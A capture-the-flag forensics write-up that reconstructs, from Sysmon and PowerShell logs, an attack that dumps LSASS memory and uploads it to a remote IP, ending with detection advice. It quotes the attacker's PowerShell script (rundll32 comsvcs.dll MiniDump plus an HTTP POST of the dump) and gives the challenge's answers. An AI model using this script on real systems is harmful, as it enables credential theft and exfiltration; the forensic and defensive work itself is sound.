---
title: forensics/system-monitoring
platform: HTB
event: swisspost-cybersec
category: forensics
tags: [evtx, sysmon, windows, credential-dumping, lsass, powershell, rundll32, comsvcs]
status: solved
difficulty: 3
---

# System-monitoring

**Flag:** answers only (5 questions, no HTB{...} flag)

**Difficulty:** 🌶️🌶️🌶️ (3/5)

**Solve script:** none (manual steps)

## Summary

The input is `Logs/`, a folder of 148 Windows event logs (`*.evtx`) in a zip protected with the usual HTB forensics password (`hackthebox`). The useful one is `Microsoft-Windows-Sysmon%4Operational.evtx` (17 MB, 21,570 records); `Microsoft-Windows-PowerShell%4Operational.evtx` has the script block log.

On 2024-09-13 at 13:42:44, `powershell.exe` (PID 7956, user `DEV\developer`) is started by `RuntimeBroker.exe` (PID 7668). At 13:42:56 it runs a script that finds `lsass` and runs `rundll32.exe C:\windows\System32\comsvcs.dll MiniDump 712 C:\temp\OJBFQIVq.dmp full`. Sysmon Event ID 10 records `powershell.exe` (7956) accessing `rundll32.exe` (8996) with `0x001fffff` (PROCESS_ALL_ACCESS). At 13:43:15 the same PowerShell process connects to `13.60.193.87:80` from source port `49776` to upload the dump.

The five answers:

1. Malicious process that accessed a remote process: **7956**.
2. Parent process name: **powershell.exe**.
3. Target process PID: **712**.
4. Target process name: **lsass.exe**.
5. C2 IP and source port: **13.60.193.87:49776**.

## Attack chain

1. `RuntimeBroker.exe` (PID 7668) spawns `powershell.exe` (PID 7956) at 13:42:44.254.
2. At 13:42:55.808 the PowerShell process runs a script block that matches `lsass` with `^[Ll].[a-zA-Z0-9]{2,4}[Ss]$`, runs `rundll32.exe comsvcs.dll MiniDump <pid> C:\temp\OJBFQIVq.dmp full`, reads the dump and POSTs it to `http://13.60.193.87`.
3. At 13:42:56.214 Sysmon Event ID 10 (T1055.001) records `powershell.exe` (7956) accessing `rundll32.exe` (8996) with `0x001fffff`.
4. At 13:42:56.216 `rundll32.exe` (8996) is created by its parent `powershell.exe` (7956) with the `comsvcs.dll MiniDump 712` command line, where 712 is `lsass.exe`.
5. At 13:43:15.965 Sysmon Event ID 3 records `powershell.exe` (7956) connecting to `13.60.193.87:80` from source port `49776`.

## Code analysis

none (no source provided)

## Steps

1. Extract the archive:

   ```
   unzip -P hackthebox a21bac8e-4155-4400-8499-747fca2346a8.zip -d src
   ```

2. Parse `src/Logs/Microsoft-Windows-Sysmon%4Operational.evtx` with `python-evtx`. There are 21,570 records; 14 are Event ID 10 (process access). List them with source, target and access:

   ```
   2024-09-13 13:35:18.865  wininit.exe (548)   -> lsass.exe (712)      0x001fffff  T1003
   2024-09-13 13:35:18.865  csrss.exe (472)     -> lsass.exe (712)      0x001fffff  T1003
   ...
   2024-09-13 13:42:56.214  powershell.exe (7956) -> rundll32.exe (8996) 0x001fffff  T1055.001
   ```

   Timestamps above are the Sysmon `UtcTime` field. The two `lsass.exe` entries are normal boot activity (`wininit`/`csrss` at 13:35:18.865 UtcTime; TimeCreated 13:35:24.179, right after the 13:35:18 boot). The malicious one is the PowerShell -> rundll32 access at 13:42:56.214, with RuleName `technique_id=T1055.001,technique_name=Dynamic-link Library Injection`.

3. Question 1 — the malicious process. The Event ID 10 source is `powershell.exe`, **PID 7956** (13:42:56.214). Its creation event (Event ID 1, 13:42:44.254) shows:

   ```
   Image          = C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
   ProcessId      = 7956
   ParentImage    = C:\Windows\System32\RuntimeBroker.exe
   ParentProcessId= 7668
   User           = DEV\developer
   IntegrityLevel = High
   ```

4. Question 2 — the parent process of the process that runs the dump. The dump is run by `rundll32.exe` (PID 8996), and its parent is `powershell.exe` (PID 7956), per the `rundll32.exe` Event ID 1 (13:42:56.216):

   ```
   Image      = C:\Windows\System32\rundll32.exe
   ProcessId  = 8996
   ParentImage= C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
   ParentProcessId = 7956
   CommandLine= "C:\Windows\system32\rundll32.exe" C:\windows\System32\comsvcs.dll MiniDump 712 C:\temp\OJBFQIVq.dmp full
   ```

   Answer: **powershell.exe**.

5. Questions 3 and 4 — the target process. The `comsvcs.dll MiniDump` argument is `712`, which is `lsass.exe` (its Event ID 1 at 13:35:18 shows `ProcessId 712`). So the target PID is **712** and the target process name is **lsass.exe**. The command is the classic `comsvcs.dll MiniDump` LSASS dump.

6. The PowerShell script block (Event ID 4104, PID 7956, 13:42:55.808) confirms the intent:

   ```powershell
   Get-Process | Where-Object { $_.Name -match '^[Ll].[a-zA-Z0-9]{2,4}[Ss]$' } | ForEach-Object {
     .\rundll32.exe C:\windows\System32\comsvcs.dll, MiniDump $_.Id C:\temp\OJBFQIVq.dmp full
     $fileContent = Get-Content -Path C:\temp\OJBFQIVq.dmp -Raw
     Invoke-RestMethod -Uri http://13.60.193.87 -Method Post -Body $fileContent -ContentType 'text/plain'
   }
   ```

7. Get the C2 connection from Event ID 3 (13:43:15.965):

   ```
   ProcessId 7956 powershell.exe
   SourceIp 10.0.2.15  SourcePort 49776
   DestinationIp 13.60.193.87  DestinationPort 80
   ```

   Answer: `13.60.193.87:49776`.

## Sample output

```
$ python3 sysmon.py 'src/Logs/Microsoft-Windows-Sysmon%4Operational.evtx' | grep -E "^10 .*'SourceProcessId': '7956'"
10 {'RuleName': 'technique_id=T1055.001,technique_name=Dynamic-link Library Injection', 'UtcTime': '2024-09-13 13:42:56.214', 'SourceProcessId': '7956', 'SourceImage': 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', 'TargetProcessId': '8996', 'TargetImage': 'C:\\Windows\\system32\\rundll32.exe', 'GrantedAccess': '0x001fffff', ...}
```

```
$ python3 sysmon.py ... | grep -E "^1 .*'ProcessId': '8996'"
Image = C:\Windows\System32\rundll32.exe
ProcessId = 8996
CommandLine = "C:\Windows\system32\rundll32.exe" C:\windows\System32\comsvcs.dll MiniDump 712 C:\temp\OJBFQIVq.dmp full
ParentImage = C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
ParentProcessId = 7956
```

```
$ python3 sysmon.py ... | grep -E "^3 .*'ProcessId': '7956'"
3 {'ProcessId': '7956', 'Image': 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', 'SourcePort': '49776', 'DestinationIp': '13.60.193.87', 'DestinationPort': '80', ...}
```

## Problems hit

- **The lsass Event ID 10 events are boot noise.** Filtering Event ID 10 by `TargetImage = lsass.exe` gives only `wininit.exe` and `csrss.exe` at 13:35:24. There is no Event ID 10 from `rundll32.exe` to `lsass.exe` in this log. The malicious Event ID 10 is `powershell.exe` (7956) -> `rundll32.exe` (8996); the lsass target (712) is in the rundll32 command line and the PowerShell script.
- **No dump file event.** There is no Sysmon Event ID 11 for `C:\temp\OJBFQIVq.dmp`, and the PowerShell log has error-handling script blocks at 13:42:56.359. The dump may have failed (the user is `DEV\developer` at High integrity, not SYSTEM), but the attempt and the C2 connection are logged.
- **XML EventID attribute.** The EventID element is `<EventID Qualifiers="">10</EventID>`, so a naive `<EventID>10</EventID>` substring search finds nothing. Parse it with a regex or XML.
- **Question wording vs Event ID 10 fields.** The Event ID 10 target of the malicious access is `rundll32.exe` (8996), but the challenge answers use the credential-dump target: `lsass.exe` (PID 712), with parent `powershell.exe` (the parent of the `rundll32.exe` that runs the dump). The Event ID 10 events with `lsass.exe` as target are only boot noise (`wininit`/`csrss`).

## Defense

- Enable Sysmon Event ID 10 logging for `lsass.exe` access (GrantedAccess `0x1010`, `0x1410`, `0x1fffff`) and alert on any non-system source process.
- Alert on `comsvcs.dll` with `MiniDump` on the command line, and on `rundll32.exe` spawned by `powershell.exe`.
- Remove `SeDebugPrivilege` from non-admin users and enable Credential Guard / LSA protection.
- Block outbound HTTP POSTs from workstations to unknown internet IPs, especially large bodies.
- Enable PowerShell script block logging (Event ID 4104) and review blocks that touch `lsass` or `Invoke-RestMethod`.

## Lessons

- Sysmon Event ID 10 is the fastest way to spot process injection, but the `RuleName` and `GrantedAccess` matter. `0x001fffff` on a freshly created child process is a strong signal.
- The target of the attack (`lsass.exe`, PID 712) can come from a command line when the Event ID 10 for it is missing or filtered.
- Cross-check the process creation (Event ID 1) parent, the script block log (4104) and the network event (Event ID 3) to build the full chain.
- A dump attempt that fails still leaks the C2 address in the network log.
